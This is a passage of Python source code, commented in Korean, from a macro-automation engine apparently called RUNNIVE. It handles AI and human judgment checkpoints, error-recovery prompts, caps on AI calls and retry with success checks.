            # 읽은 값까지 - 가 연결된 AI에게 갔다. 이름 목록은 옛 답 방식(values로 숫자 변수 고치기)의 검사에 쓴다.
            # 실행할 때 받는 입력도 질문 글과 같은 규칙으로 찾는다(비밀 입력은 빠진다) - 예전엔 변수만 봐서 창 없는 AI가 값 대신
            # `${상품}` 글자만 받았다(2027-01-02 디버깅).
            "variables": {name: value for name in dict.fromkeys(
                m.group(1).strip() for m in PLACEHOLDER_RE.finditer(str(cond.get("agent_prompt") or "")))
                for found, value in [self._runtime_lookup(name)] if found},
            "variable_names": sorted(self.variables),
            "progress": dict(self.execution_status),
        }
        if self._run_secret_inputs:
            payload["secret_names"] = sorted(self._run_secret_inputs)   # 이름만 - 창 없는 AI가 묻지 못한 까닭을 알린다
        if cond.get("remote_exclude"):
            payload["remote_exclude"] = list(cond["remote_exclude"])
        if cond.get("agent_quota_wait"):
            payload["quota_wait"] = True        # 💳 창 없이 묻는 AI가 한도에 걸리면 풀릴 때까지 기다렸다 다시(4차 점검 E4)
        regions = []
        for raw in cond.get("search_regions") or []:
            if not isinstance(raw, (list, tuple)) or len(raw) != 4:
                continue
            try:
                left, top, right, bottom = (int(value) for value in raw)
            except (TypeError, ValueError):
                continue
            if right > left and bottom > top:
                regions.append([left, top, right, bottom])
        photo_window = cond.get("agent_photo_window")
        if not regions and isinstance(photo_window, dict):
            found, problem = self._judgment_window_box(photo_window)
            if problem:
                return judgment.result("invalid", problem=problem)
            regions.append(list(found["box"]))
            payload["capture_window"] = found["hwnd"]
        if regions:
            # One union capture keeps a checkpoint to one image even if the author selected
            # several nearby regions. The original rectangles remain available for explanation.
            payload["capture_regions"] = regions
            payload["capture_region"] = [
                min(region[0] for region in regions),
                min(region[1] for region in regions),
                max(region[2] for region in regions),
                max(region[3] for region in regions),
            ]

        started_at = self._now()
        decision = value = None
        for position, executor in enumerate(ready):
            has_next = position + 1 < len(ready)
            # 연결된 AI는 다음 실행기가 있을 때만 정해진 시간까지 기다린다(AI만 적었으면 트리거 제한 시간대로).
            step_limit = self.AGENT_ANSWER_WAIT if (executor == "connected_agent" and has_next) else None
            outcome, decision = self._ask_judgment_executor(
                payload, executor, checkpoint_id, started_at, timeout, step_limit)
            if outcome == "stopped":
                return None
            if outcome == "timeout":
                return judgment.result("timeout", executor=executor,
                                       problem=f"{timeout:g}초 안에 답이 오지 않았습니다")
            if outcome == "no_answer":
                failure = judgment.result("timeout", executor=executor,
                                          problem=f"{step_limit:g}초 안에 답이 오지 않았습니다")
            elif decision["status"] != "decided":
                failure = judgment.result(decision["status"], executor=decision.get("executor"),
                                          message=decision.get("message", ""), problem=decision.get("message", ""))
            else:
                value, problem = judgment.validate_answer(payload["output"], decision["value"])
                if not problem:
                    break
                failure = judgment.result("invalid", executor=decision.get("executor"), problem=problem)
            if not has_next:
                return failure
            if self.update_status:
                self.update_status(
                    f"🤖 {judgment.EXECUTOR_LABELS[executor]}이(가) 답하지 못했습니다"
                    f"({judgment.STATUS_LABELS.get(failure['status'], failure['status'])}) - "
                    f"{judgment.EXECUTOR_LABELS[ready[position + 1]]}에게 질문합니다."
                    + (" 연결된 AI는 대화 중일 때만 답합니다 - 항상 AI에게 요청하려면 ⚙️ 설정 → AI 연결 → 창 없이 질문을 사용하세요."
                       if executor == "connected_agent" and outcome == "no_answer" else ""))
        self._apply_judgment_values(decision.get("values") or {})
        if output.get("into"):
            self.variables[output["into"]] = judgment.stored_value(output, value)
            self._mark_variable_changed(output["into"])
        decided_by = decision.get("executor") or executor
        if decided_by != "human" and not self.dry_run:
            # AI가 이번 실행의 길을 정했다 - 뒤의 되돌릴 수 없는 액션은 사람이 확인한다(_guard_irreversible).
            self._ai_steered = {"what": str(cond.get("name") or checkpoint_id),
                                "by": judgment.EXECUTOR_LABELS.get(decided_by, "AI")}
        res = judgment.result("decided", value=value, executor=decision.get("executor"),
                              message=decision.get("message", ""))
        if not internal_output:
            self._record_judgment(cond, output, options, choices, value, decision.get("executor"))
        if self.update_status:
            label = judgment.answer_label(output, value, choices)
            tail = f" — {res['message']}" if res.get("message") else ""
            stored = f" → ${{{output['into']}}}" if output.get("into") else ""
            self.update_status(f"🤖 AI 판단 완료: {label}{stored}{tail}")
        return res

    def _fixed_judgment(self, cond):
        """📌 굳힌 답(agent_fixed = {"value": ...}). 기록이 늘 같은 답을 보여 사용자가 굳힌 판단이다.
        없으면 None, 있으면 (출력, 값, 문제). 답이 지금 형식에 안 맞으면(후보를 고쳤다 등) 문제를 돌려준다 -
        다른 후보로 몰래 바꾸거나 AI에게 다시 묻지 않는다."""
        fixed = cond.get("agent_fixed")
        if not isinstance(fixed, dict) or "value" not in fixed:
            return None
        try:
            output = judgment.normalize_output(cond.get("agent_output"))
        except judgment.JudgmentSpecError as exc:
            return {"type": "boolean"}, None, f"판단 설정 오류: {exc}"
        value, problem = judgment.validate_answer(output, fixed["value"])
        if problem:
            return output, None, (f"고정한 답이 지금 판단 형식에 맞지 않습니다({problem}) - 조건 수정 창에서 "
                                  "'다시 AI에게 질문'을 누르거나 다시 고정하세요")
        return output, value, None

    def _use_fixed_judgment(self, cond, output, value, problem):
        """굳힌 답으로 판단을 끝낸다. 판단 기록(졸업 제안)에는 남기지 않는다 - 물어서 얻은 답이 아니다."""
        if not problem and output.get("into"):
            problem = judgment.store_problem(output, self.variables)
        if problem:
            return judgment.result("invalid", problem=problem)
        if output.get("into"):
            self.variables[output["into"]] = judgment.stored_value(output, value)
            self._mark_variable_changed(output["into"])
        if self.update_status:
            label = judgment.answer_label(output, value, judgment.choices_of(cond))
            stored = f" → ${{{output['into']}}}" if output.get("into") else ""
            self.update_status(f"📌 고정한 답으로 진행: {label}{stored} (AI·사용자에게 질문하지 않음)")
        return judgment.result("decided", value=value, message="고정한 답")

    # ── 실패하면 물어보기(on_error="ask") ──────────────────────────────────────
    # 실패한 그 자리에서 멈추고 묻는다: 먼저 연결된 AI(붙어 있으면), AI가 정하지 못하거나 답이 없으면
    # 사람(앱 질문 창). 답은 다시 시도·건너뛰기·멈추기 셋뿐이다 - 묻는 쪽이 매크로를 고치지는 않는다
    # (고칠 곳은 실행 뒤 실패 기록 → AI 수정안으로). 창 없이 묻는 터미널 AI(claude_cli·codex_cli)는
    # 쓰지 않는다 - 화면을 AI 회사로 보내는 실행기라 판단 단계에 이름을 적은 경우에만 쓴다는 약속이다.
    ON_ERROR_CHOICES = ("다시 시도", "건너뛰기", "정지")
    ON_ERROR_RETRY_MAX = 3        # 같은 단계를 다시 시도할 수 있는 횟수(그 뒤엔 건너뛰기·정지만)
    ON_ERROR_AI_WAIT = 60.0       # 사람 창구가 없는 실행에서 연결된 AI의 답을 기다리는 시간(그 뒤엔 멈춤)
    ON_ERROR_OUTCOME = {"stop": "매크로 정지", "continue": "계속 진행", "retry": "다시 시도"}

    def _on_error_choice(self, action, why, login=None):
        """실패한 액션을 어떻게 할지 → 'stop' | 'continue' | 'retry'. on_error가 ask일 때만 묻는다.

        login: 실패한 페이지가 로그인 화면처럼 보인 이유. 그러면 **사람에게만** 묻는다 - 로그인은
        비밀번호를 다루는 일이라 AI에게 맡기지 않는다."""
        mode = action.get("on_error") or "continue"
        if mode != "ask":
            return "stop" if mode == "stop" else "continue"
        if self.dry_run or not self.is_running:
            return "continue"     # 리허설은 묻지 않는다(실제 실행이면 여기서 물어봅니다)
        attempt = self._on_error_attempt
        options = list(self.ON_ERROR_CHOICES if attempt < self.ON_ERROR_RETRY_MAX
                       else self.ON_ERROR_CHOICES[1:])
        what = self._describe_action_intent(action)
        if login:
            prompt = (f"'{what}' 액션에서 로그인 화면이 나왔습니다({login}). 로그인이 풀렸을 수 있습니다."
                      " 그 브라우저(🌐 패널 또는 RUNNIVE가 연 Edge 창)에서 직접 로그인한 뒤 다시 시도를 누르세요."
                      + (f" (이미 {attempt}번 다시 시도했습니다)" if attempt else ""))
        else:
            prompt = (f"'{what}' 액션이 실패했습니다: {why}"
                      + (f" (이미 {attempt}번 다시 시도했습니다)" if attempt else "")
                      + " 다시 시도할까요, 이 액션만 건너뛰고 계속할까요, 매크로를 정지할까요?"
                      + " 화면을 보고 정하세요. 매크로를 수정해야 하면 정지를 선택하세요.")
        cond = {"name": f"실패 처리: {action.get('name') or what}", "agent_prompt": prompt,
                "agent_checkpoint_id": f"on_error:{action.get('name') or what}"}
        output = {"type": "choice", "options": options}
        # 판단과 같은 순서 넘기기(_request_judgment): 연결된 AI가 AGENT_ANSWER_WAIT초 안에 못 정하면 사람에게.
        # 사람 창구가 없는 실행에서는 AI도 그만큼만 기다리고 멈춘다 - 아무도
        # 답할 수 없는 질문을 끝없이 기다리지 않게.
        # 명령 실행은 실패해도 이미 일부를 해 버렸을 수 있다(메일 한 통은 보냈다 등). 다시 할지는 사람만 정한다 -
        # AI가 '다시 시도'를 고르면 되돌릴 수 없는 일이 두 번 될 수 있다. 로그인 화면도 사람만(비밀번호).
        # 🏦 키보드 보안이 도는 PC에서 브라우저에 키를 보낸 실행이면, 실패가 비밀번호 칸 때문일 수 있다 - 다시 시도가 쌓이면
        # 은행·관공서 계정이 잠긴다(보통 5번). AI·텔레그램이 '다시 시도'를 고르지 못하게 하고 사람에게 알린다(4차 점검 C2).
        keysec = "keysec" in (getattr(self, "_input_target_noted", None) or set())
        if keysec and not login:
            prompt += (" ⚠️ 키보드 보안 프로그램이 실행되는 PC에서 브라우저에 텍스트를 입력했습니다. 비밀번호·인증서 입력란이라면 RUNNIVE 입력이"
                       " 틀린 값으로 들어가 다시 시도할 때마다 오류가 쌓여 계정이 잠길 수 있습니다 - 직접 입력한 뒤 선택하세요.")
            cond["agent_prompt"] = prompt
        # 되돌릴 수 없는 액션(보내기·삭제·결제)이 실패했으면 다시 할지·넘길지도 사람만 정한다 - 반쯤 보낸 뒤일 수 있다.
        human_only = bool(login) or keysec or action.get("type") == "run_command" or bool(self._irreversible_reason(action))
        executors = ["human"] if human_only else ["connected_agent", "human"]
        if human_only:
            # 📱 밖에서 답하기(텔레그램 버튼)로는 '다시 시도'를 고르지 못한다 - PC 앞에서 보고 정할 일이다.
            cond["remote_exclude"] = ["다시 시도"]
        no_human = self.human_judgment_callback is None
        res = self._request_judgment(dict(cond, agent_executors=executors),
                                     self.ON_ERROR_AI_WAIT if no_human else 0.0, internal_output=output)
        if res is None:
            return "stop"     # 사용자가 세웠다
        if res["status"] != "decided":
            # 물을 곳이 없다 - 실패를 모른 척 넘어가지 않고 멈춘다
            if self.update_status:
                self.update_status("⚠️ 실패 처리를 질문할 곳이 없어 매크로를 정지합니다.")
            return "stop"
        return {"다시 시도": "retry", "건너뛰기": "continue"}.get(res["value"], "stop")

    def _after_on_error(self, choice):
        """_on_error_choice의 답대로: 멈추기는 여기서 멈추고, 다시 시도는 실행 자리에 알린다."""
        if choice == "stop":
            self.is_running = False
            raise MacroTriggerException()
        self._on_error_retry = choice == "retry"

    def _run_retrying(self, run, action):
        """on_error=ask에서 '다시 시도'를 고르면 같은 액션을 다시 돈다(최대 ON_ERROR_RETRY_MAX번)."""
        previous_attempt, previous_retry = self._on_error_attempt, self._on_error_retry
        self._on_error_attempt = 0
        self._on_error_retry = False
        try:
            result = run(action)
            while self._on_error_retry and self.is_running:
                self._on_error_retry = False
                self._on_error_attempt += 1
                if self.update_status:
                    self.update_status(f"🔁 실패한 액션을 다시 시도합니다({self._on_error_attempt}번째).")
                result = run(action)
            return result
        finally:
            self._on_error_attempt, self._on_error_retry = previous_attempt, previous_retry

    # 🧮 AI 질문 상한 - 값은 backend/ai_call_budget.py와 같다(시험이 맞춰 본다). PC 안 AI(local_ai)는 회사 사용 한도가 없어 세지 않는다.
    AI_CALLS_PER_RUN_DEFAULT = 20
    AI_CALL_EXTEND_STEP = 10
    AI_CALL_COUNTED_EXECUTORS = ("connected_agent", "claude_cli", "codex_cli")

    def _ai_call_allowed(self):
        """AI에게 한 번 더 물어도 되나 → True(물음, 한 번 셈) | False(묻지 않음 - 다음 실행기로) | None(사람이 멈추기를 골랐다).

        '무한 반복 + AI 판단' 매크로가 바퀴마다 물어 사용자의 Claude·Codex 사용 한도를 다 태웠다(2026-11-24 제품 평가).
        상한에 닿으면 **끊지 않고 멈춰서 사람에게 묻는다** - 이번 실행(오늘)만 N번 더 / 멈추기. 중간에 끊으면 하던 일이 반만
        된 채 남는다. 물을 사람이 없는(무인) 실행이면 더 묻지 않는다 - 그 판단은 다음 실행기로 넘어가거나 실패로 멈춘다."""
        try:
            limits = self.ai_call_limits() if callable(self.ai_call_limits) else {}
        except Exception:
            limits = {}
        try:
            per_run = max(1, int(limits.get("per_run") or self.AI_CALLS_PER_RUN_DEFAULT))
        except (TypeError, ValueError):
            per_run = self.AI_CALLS_PER_RUN_DEFAULT
        if self._ai_calls_this_run >= per_run + self._ai_run_extra:
            more = self._ask_ai_call_extension("run", per_run + self._ai_run_extra)
            if more is not True:
                return more
            self._ai_run_extra += self.AI_CALL_EXTEND_STEP
        budget = self.ai_call_budget
        if budget is not None:
            ok, _used, cap = budget.try_take()
            if not ok:
                more = self._ask_ai_call_extension("day", cap)
                if more is not True:
                    return more
                budget.extend(self.AI_CALL_EXTEND_STEP)
                ok, _used, cap = budget.try_take()
                if not ok:
                    return False
        self._ai_calls_this_run += 1
        return True

    def _ask_ai_call_extension(self, scope, cap):
        """상한에 닿았다 - 사람에게 'N번 더' / '멈추기'를 묻는다 → True(더) | False(물을 사람이 없음) | None(멈추기·정지).
        Claude·Codex 쪽 사용 한도(💳)와 말을 가른다 - 섞이면 앱 고장으로 안다."""
        more = f"이번 실행만 {self.AI_CALL_EXTEND_STEP}번 더" if scope == "run" else f"오늘만 {self.AI_CALL_EXTEND_STEP}번 더"
        what = f"이번 실행에서 AI에게 {cap}번" if scope == "run" else f"오늘 AI에게 {cap}번"
        prompt = (f"🧮 RUNNIVE에서 정한 AI 질문 상한에 도달했습니다 — {what} 확인했습니다. Claude·Codex의 사용 한도와는 별개로 "
                  "RUNNIVE에서 설정한 제한입니다(⚙️ 설정 → AI 연결에서 변경합니다). 계속 확인할까요, 정지할까요? "
                  "매크로가 같은 질문을 계속 반복하면 정지하고 수정하세요.")
        self._note_run_issue("warn", "ai_call_cap", f"🧮 AI 질문 상한({what})에 도달했습니다")
        if self.human_judgment_callback is None:
            if self.update_status:
                self.update_status(f"🧮 AI 질문 상한({what})에 도달했는데 확인할 사용자가 없어, AI에게 더 질문하지 않습니다.")
            return False
        if self.update_status:
            self.update_status(f"⏸ {prompt}")
        cond = {"name": "AI 질문 상한", "agent_prompt": prompt, "agent_checkpoint_id": f"ai_call_cap:{scope}"}
        res = self._request_judgment(dict(cond, agent_executors=["human"]), 0.0,
                                     internal_output={"type": "choice", "options": [more, "정지"]})
        if res is None:
            return None
        if res["status"] != "decided":
            return False
        if res["value"] == more:
            if self.update_status:
                self.update_status(f"🧮 {more} 확인합니다.")
            return True
        if self.update_status:
            self.update_status("🧮 AI 질문 상한에서 사용자가 정지를 선택해 매크로를 정지합니다.")
        self.is_running = False
        return None

    def _ask_judgment_executor(self, payload, executor, checkpoint_id, started_at, timeout, step_limit):
        """실행기 하나에게 묻고 기다린다 → (결과, 답). 결과: "answered" | "stopped" | "timeout"(트리거 제한
        시간 끝) | "no_answer"(이 실행기에게 준 시간 끝 - 다음 실행기로). 끝나면 그 창구의 요청을 거둔다.
        실행기마다 **사본**을 보낸다 - 같은 꾸러미를 고쳐 쓰면 앞 실행기에게 보낸 질문의 '누구에게'까지 바뀐다."""
        hidden = "🤖 보안 키 보관함을 읽지 못해 연결된 AI에게 질문을 전송하지 않습니다. RUNNIVE의 질문 창에서 답해 주세요."
        if self._agent_cannot_see(executor):
            executor, step_limit = "human", None        # 판단 실행기에 사용자가 없어도 실행을 멈추지 않고 사용자가 답한다
            if self.update_status:
                self.update_status(hidden)
        if executor in self.AI_CALL_COUNTED_EXECUTORS:
            allowed = self._ai_call_allowed()
            if allowed is None:
                return "stopped", None
            if not allowed:
                return "answered", {"status": "unavailable", "executor": executor,
                                    "message": "🧮 RUNNIVE에서 정한 AI 질문 상한에 도달해 AI에게 질문하지 않았습니다"}
        payload = dict(payload, executor=executor)
        with self._agent_decision_lock:
            self._active_agent_checkpoint = payload
            self._agent_decisions.pop(checkpoint_id, None)
            self._agent_decision_event.clear()
        if self.update_status:
            self.update_status(f"🤖 AI 판단 대기({judgment.EXECUTOR_LABELS[executor]}): {payload['prompt']}")
        self._publish_agent_checkpoint(payload, executor)
        asked_at = self._now()
        hand_over = False
        asking_human = executor == "human"
        self._asking_human += asking_human
        try:
            while self.is_running:
                self._wait_while_paused()
                # 판단을 기다리는 동안에도 '전체 실행 시간'은 지킨다 - 예전엔 이 대기에서 그 제한이 안 걸려
                # "1시간만 돌기"로 둔 매크로가 사람 답을 밤새 기다렸다.
                self._enforce_global_duration()
                with self._agent_decision_lock:
                    decision = self._agent_decisions.pop(checkpoint_id, None)
                    if decision is not None:
                        return "answered", decision
                    self._agent_decision_event.clear()
                if self._agent_cannot_see(executor):    # AI의 답을 기다리는 동안 보관함을 못 읽게 됐다
                    hand_over = True                    # 거둔 뒤 처음부터 다시 물으면 사용자에게 간다
                    break
                wait_seconds = 0.1
                now = self._now()
                if timeout > 0:
                    remaining = timeout - (now - started_at)
                    if remaining <= 0:
                        return "timeout", None
                    wait_seconds = min(wait_seconds, remaining)
                if step_limit is not None:
                    left = step_limit - (now - asked_at)
                    if left <= 0:
                        return "no_answer", None
                    wait_seconds = min(wait_seconds, left)
                self._agent_decision_event.wait(timeout=wait_seconds)
            if not hand_over:
                return "stopped", None
        finally:
            self._stall_waited += self._now() - asked_at
            self._asking_human -= asking_human
            with self._agent_decision_lock:
                self._active_agent_checkpoint = None
            self._publish_agent_checkpoint(None, executor)
        return self._ask_judgment_executor(payload, executor, checkpoint_id, started_at, timeout, step_limit)

    def _record_judgment(self, cond, output, options, choices, value, executor):
        """판단 기록 한 줄을 넘긴다(값 저장은 최소로 - judgment_history 머리말). 기록 실패는 실행을 막지 않는다."""
        callback = self.judgment_record_callback
        if callback is None or self.dry_run:
            return
        # 매크로 이름은 실행 방식과 무관하게 같아야 한다 - 사람 실행은 "주간 보고", AI 실행은 "주간 보고.ams"·
        # "current"로 따로 쌓여 AI 실행의 답이 제안에 안 잡혔다. 확장자를 떼고, AI 실행이 '지금 열린 매크로'를
        # 돌렸으면 그 파일 이름(judgment_macro_key)을 쓴다. 저장 안 한 매크로는 이름이 없어 남기지 않는다
        # (이름 없는 매크로끼리 한 칸에 섞였다).
        import os as _os
        macro = str(getattr(self, "judgment_macro_key", None) or self.macro_name or "").strip()
        if macro.lower().endswith((".ams", ".json")):
            macro = _os.path.splitext(macro)[0]
        if not macro or macro == "current":
            return
        try:
            from backend import judgment_history as jh
            kind = output.get("type") or "boolean"
            rec = {"macro": macro, "condition": cond.get("name") or "",
                   "prompt_sha": jh.prompt_hash(cond.get("agent_prompt") or judgment.DEFAULT_PROMPT),
                   "kind": kind, "executor": executor, "at": time.time()}
            if kind == "boolean":
                rec.update(value=bool(value), label=judgment.answer_label(output, value, choices))
            elif kind == "choice":
                templates = output.get("options") or []
                at = options.index(value) if options and value in options else -1
                if at >= 0 and at < len(templates) and "${" not in str(templates[at]):
                    rec["label"] = str(value)             # 매크로에 글자 그대로 적힌 후보
                else:
                    rec["hash"] = jh.value_hash(value)    # 실행 중 만든 후보 - 값은 남기지 않는다
            else:
                rec["hash"] = jh.value_hash(value)
            callback(rec)
        except Exception as exc:
            self._log_and_notify("AI 판단 기록을 저장하지 못했습니다", exc, once_key="judgment_history")

    def _apply_judgment_values(self, values):
        """옛 MCP 응답의 `values`(이름:숫자). boolean 판단과 함께 숫자 변수를 고치던 길 - 그대로 둔다."""
        for name, value in values.items():
            # **여기도 변수를 바꾸는 길이다.** 예전에는 값만 꽂고 변화 표시를 안 남겼는데,
            # 정체 감시(_check_variable_stall)는 그 표시로 "매크로가 움직이고 있나"를 본다.
            # AI 판단이 값을 갱신하는 것이 유일한 움직임인 흐름에서는 멀쩡히 도는 매크로를
            # 멈춘 것으로 보고 **디스코드·텔레그램 알림을 쏜다.** 헛알람은 밤중에 사람을
            # 깨울 뿐 아니라, 진짜 멈췄을 때의 알림까지 못 믿게 만든다.
            if name not in self.variables:
                self._warn_step(
                    f"🤖 AI가 없는 변수 '{name}'에 값을 입력하려 했습니다 - 무시합니다",
                    KeyError(name), once_key=f"agent_decision_novar:{name}")
                continue
            try:
                숫자 = float(value)
            except (TypeError, ValueError) as exc:
                # 조용히 넘기면 AI는 값을 넣었다고 믿고 다음 단계로 간다. 그 다음이
                # 그 변수로 갈라지는 흐름이면 엉뚱한 길로 들어선다.
                self._warn_step(
                    f"🤖 AI가 변수 '{name}'에 준 값이 숫자가 아닙니다 - 그대로 둡니다",
                    exc, once_key=f"agent_decision_badvalue:{name}")
                continue
            self.variables[name] = 숫자
            self._mark_variable_changed(name)

    def _wait_for_agent_decision(self, cond, timeout=0.0):
        """True/False=판단됨(number·text·choice는 값을 얻으면 True), None=정지했거나 판단 실패.
        판단 실패는 여기서 기록하고 매크로를 멈춘다 - 호출한 트리거가 '아니오' 갈래로 가지 않게."""
        res = self._request_judgment(cond, timeout=timeout)
        if res is None:
            return None
        if res["status"] != "decided":
            self._fail_judgment(cond, res)
            return None
        if judgment.output_of(cond).get("type", "boolean") == "boolean":
            return bool(res["value"])
        return True

    def _execute_agent_checkpoint_trigger(
        self, cond, cfg, *, has_target=False,
        seq_tasks_key="sequence_tasks", after_seq_key="after_sequence",
        timeout=0.0,
    ):
        detected = self._wait_for_agent_decision(cond, timeout=timeout)
        if detected is None:
            return
        if detected:
            self._fire_trigger_alert(cfg, cond=cond)
            if has_target:
                self._execute_trigger_target(cfg)
            self._apply_trigger_directive(cfg, cfg.get("after_trigger", "resume"))
            return
        nd_action = cfg.get("not_detected_action", "skip")
        if nd_action != "skip":
            self._apply_trigger_directive(
                cfg, nd_action, seq_tasks_key=seq_tasks_key, after_seq_key=after_seq_key)

    def _consume_signal(self, name, expect="ok"):
        """보관함에 원하는 신호가 있으면 꺼내 쓰고 True.

        **꺼내면 없어진다.** 안 그러면 반복 사이클이 같은 신호로 매번 발동한다.
        """
        if expect not in SIGNAL_EXPECT:
            # 모르는 기대값은 어떤 신호와도 안 맞아서 이 조건이 영영 안 걸린다. 신호는
            # 이미 도착해 보관함에 들어와 있는데 말이다 - 사용자는 보낸 쪽을 의심하게 된다.
            self._warn_step(
                f"📨 신호 조건의 기대 상태 '{expect}'를 알 수 없어 '{SIGNAL_EXPECT[0]}'로 처리합니다"
                f" (사용할 수 있는 값: {', '.join(SIGNAL_EXPECT)})",
                ValueError(bad_value_note(expect)),
                once_key=f"signal_expect:{name}:{expect!r}")
            expect = SIGNAL_EXPECT[0]
        got = self._signal_inbox.get(name)
        if not got:
            return False
        if expect != "any" and got["status"] != expect:
            return False   # 완료를 기다리는데 오류가 왔다 - 아직 아니다(보관함엔 남겨둔다)
        self._signal_inbox.pop(name, None)
        if self.update_status:
            age = max(0.0, self._now() - got["at"])
            self.update_status(f"📨 '{name}' 신호로 진행합니다 ({age:.1f}초 전에 받음)")
        return True

    def _wait_for_retry_success(self, cond, timeout, expect_gone=False):
        """재시도의 '성공 확인'. 제한 시간 안에 조건이 **원하는 상태**가 되면 True.

        트리거의 appear/disappear(가장자리 감지)와 **다르게 지금 상태를 그대로 본다.** 재시도는
        "원하는 화면에 도달했는가"를 묻는 것이라, 확인하는 순간 이미 그 상태면 성공이 맞다.
        가장자리 감지를 쓰면 "액션 전부터 이미 성공 화면이었던" 정상 상황을 실패로 오판한다.

        `expect_gone`이 여기 있어야 하는 이유: 예전에는 이 함수가 "조건이 **나타나면** True"만
        답하고, 부르는 쪽에서 `ok = not ok`로 뒤집었다. 그러면 사라지길 기다리는 경우가
        정확히 거꾸로 판정된다 - 조건이 보이는 순간 이 함수가 True를 돌려주고, 뒤집혀서
        "실패"가 되기 때문이다.

        도움말의 예시가 바로 그 경우다: **"로딩중"이 사라지면 성공.** 버튼을 누르면 로딩이
        잠깐 뜨는 것이 정상인데, 그 순간을 실패로 보고 **버튼을 다시 누른다**(실측 3회).
        주문·전송 같은 액션이면 여러 번 하는 사고가 된다.

        그래서 기다림 자체가 원하는 상태를 알아야 한다. 이미 그 상태면 첫 폴링에 바로
        끝나므로, 사라진 것을 확인하려고 제한 시간을 다 쓰던 낭비도 함께 없어진다.
        """
        start = self._now()
        while self.is_running:
            self._check_global_duration()
            needs_screenshot = cond.get("cond_type", "image") in ["image", "text"]
            needs_ocr_full = condition_needs_full_ocr(cond)
            shot, text_full, origin = self._capture_for_conditions(needs_screenshot, needs_ocr_full)
            detected = bool(self._evaluate_single_condition(cond, shot, text_full, origin))
            if detected != expect_gone:      # 나타나길 원하면 detected, 사라지길 원하면 not detected
                return True
            if (self._now() - start) >= timeout:
                return False
            self._interruptible_poll_sleep(self._poll_delay_within(self._next_poll_delay(cond), start + timeout))
        return False

    def _run_action_with_retry(self, action):
        """액션을 실행하고, '성공 확인'이 켜져 있으면 확인한 뒤 실패 시 다시 실행한다.

        왜 필요한가: 프로그램은 클릭이 **먹혔는지 스스로 알 수 없다.** 마우스는 눌렸으니
        엔진 입장에서는 언제나 성공이다. 그래서 "성공했으면 이게 보여야 한다"를 조건으로
        받아, 그 조건이 안 잡히면 다시 실행한다. 자동화가 깨지는 가장 흔한 원인인
        "가끔 안 눌림"이 이걸로 상당 부분 덮인다.

        재시도 내역은 **반드시 실행 로그에 남긴다.** 조용히 재시도하면 사용자에게는
        "왜 이렇게 느리지"만 남고 어디가 불안정한지 영영 알 수 없다. 어느 액션이 몇 번
        만에 성공하는지가 보여야 그 지점을 고칠 수 있다.
        """
        if not action.get("retry_enabled"):
            self._execute_single_action(action)
            return

        raw_cond_idx = action.get("retry_cond_index")
        c_idx = self._reference_index(raw_cond_idx, len(self.conditions))
        if c_idx is None:
            # 조건이 지워졌거나 잘못 가리키고 있다. 조용히 무시하면 사용자는 재시도가
            # 도는 줄 알고 있으므로, 알리고 평소대로 한 번만 실행한다.
            self._warn_step(
                f"'{action.get('name', '')}'의 성공 확인 조건을 찾을 수 없어 재시도를 건너뜁니다",
                ValueError(str(raw_cond_idx)), once_key=f"retry_nocond_{action.get('name', '')}")
            self._execute_single_action(action)
            return

        cond = self.conditions[c_idx]
        if cond.get("cond_type") == "agent":
            # AI 판단은 화면을 되풀이해 살펴보는 조건이 아니라 한 번 묻고 답을 기다리는 단계다. 여기서는
            # 묻지 않고 늘 '못 찾음'으로 보였고, 그래서 '보내기' 같은 액션을 최대 횟수만큼 되풀이했다.
            # 화면·서버는 이 조합을 막지만, 예전 파일에 남아 있으면 되풀이하지 않고 한 번만 실행한다.
            self._warn_step(
                f"'{action.get('name', '')}'의 성공 확인 조건 '{cond.get('name') or ''}'은 AI 판단이라 "
                "재시도 확인에 사용할 수 없습니다 - 재시도 없이 한 번만 실행합니다",
                ValueError("agent condition as retry check"),
                once_key=f"retry_agentcond_{action.get('name', '')}")
            self._execute_single_action(action)
            return
        expect_gone = (action.get("retry_expect", "appear") == "disappear")
        raw_timeout = action.get("retry_timeout", 3.0)
        raw_max_retry = action.get("retry_max", 3)
        try:
            timeout = float(raw_timeout) * unit_to_seconds_multiplier(
                action.get("retry_timeout_unit", "s"))
        except (TypeError, ValueError, OverflowError):
            timeout = math.nan
        try:
            max_retry = int(raw_max_retry)
        except (TypeError, ValueError, OverflowError):
            max_retry = -1
        invalid_max = (
            isinstance(raw_max_retry, bool)
            or (isinstance(raw_max_retry, float) and raw_max_retry != max_retry)
            or max_retry < 0)
        if not math.isfinite(timeout) or timeout < 0 or invalid_max:
            self._warn_step(
                f"'{action.get('name', '')}'의 재시도 설정이 잘못되어 재시도를 건너뜁니다",
                ValueError(f"timeout={raw_timeout}, max={raw_max_retry}"),
                once_key=f"retry_badsettings_{action.get('name', '')}")
            self._execute_single_action(action)
            return
        name = action.get("name", "액션")
        cond_name = cond.get("name", "")

        if self.dry_run:
            self._emit_dry_run("log",
                f"🔁 '{name}': 실행 후 '{cond_name}'이(가) "
                f"{'사라지는지' if expect_gone else '나타나는지'} {timeout:g}초 확인, "
                f"실패 시 최대 {max_retry}번 재시도")
            self._execute_single_action(action)
            return

        attempt = 0
        runs = 0
        if self._is_own_step(action):
            self._step_moves(confirm=True)      # 성공 확인까지 끝나야 마친 것이다
        while self.is_running:
            self._execute_single_action(action)
            runs += 1

            # 뒤집지 않는다 - 기다림 자체가 무엇을 기다리는지 안다
            # (예전에 여기서 뒤집다가 '사라지면 성공'이 거꾸로 판정됐다).
            ok = self._wait_for_retry_success(cond, timeout, expect_gone)
            if not ok and self.is_running:
                # **다시 누르기 전에 한 번 더 기다린다**(4차 점검 A4). 예전엔 확인 시간 안에 결과가 안 보이면 바로 다시
                # 눌러서, 서버가 3.5초 걸린 날 '보내기'가 두 번 나갔다. 늦게라도 결과가 보이면 다시 누르지 않는다.
                ok = self._wait_for_retry_success(cond, timeout, expect_gone)
                if ok and getattr(self, "update_status", None):
                    self.update_status(f"✓ '{name}' 결과가 늦게 확인됐습니다 - 다시 누르지 않았습니다")
            if ok:
                if runs > 1 and getattr(self, "update_status", None):
                    # 사실대로: 몇 번 실행했는지(같은 일이 여러 번 일어났을 수 있다).
                    self.update_status(f"✓ '{name}' 성공 - 모두 {runs}번 실행했습니다")
                return

            if str(action.get("type") or "") in self.NO_REPEAT_ON_RETRY:
                # 붙여넣기를 다시 하면 글이 칸에 두 번 들어간다 - 다시 하지 않고 실패로 넘긴다.
                if getattr(self, "update_status", None):
                    self.update_status(f"⚠️ '{name}' 확인 실패 - 붙여넣기는 다시 하지 않습니다(글이 두 번 들어감)")
                break

            attempt += 1
            self._emit_metric("retry_attempts")
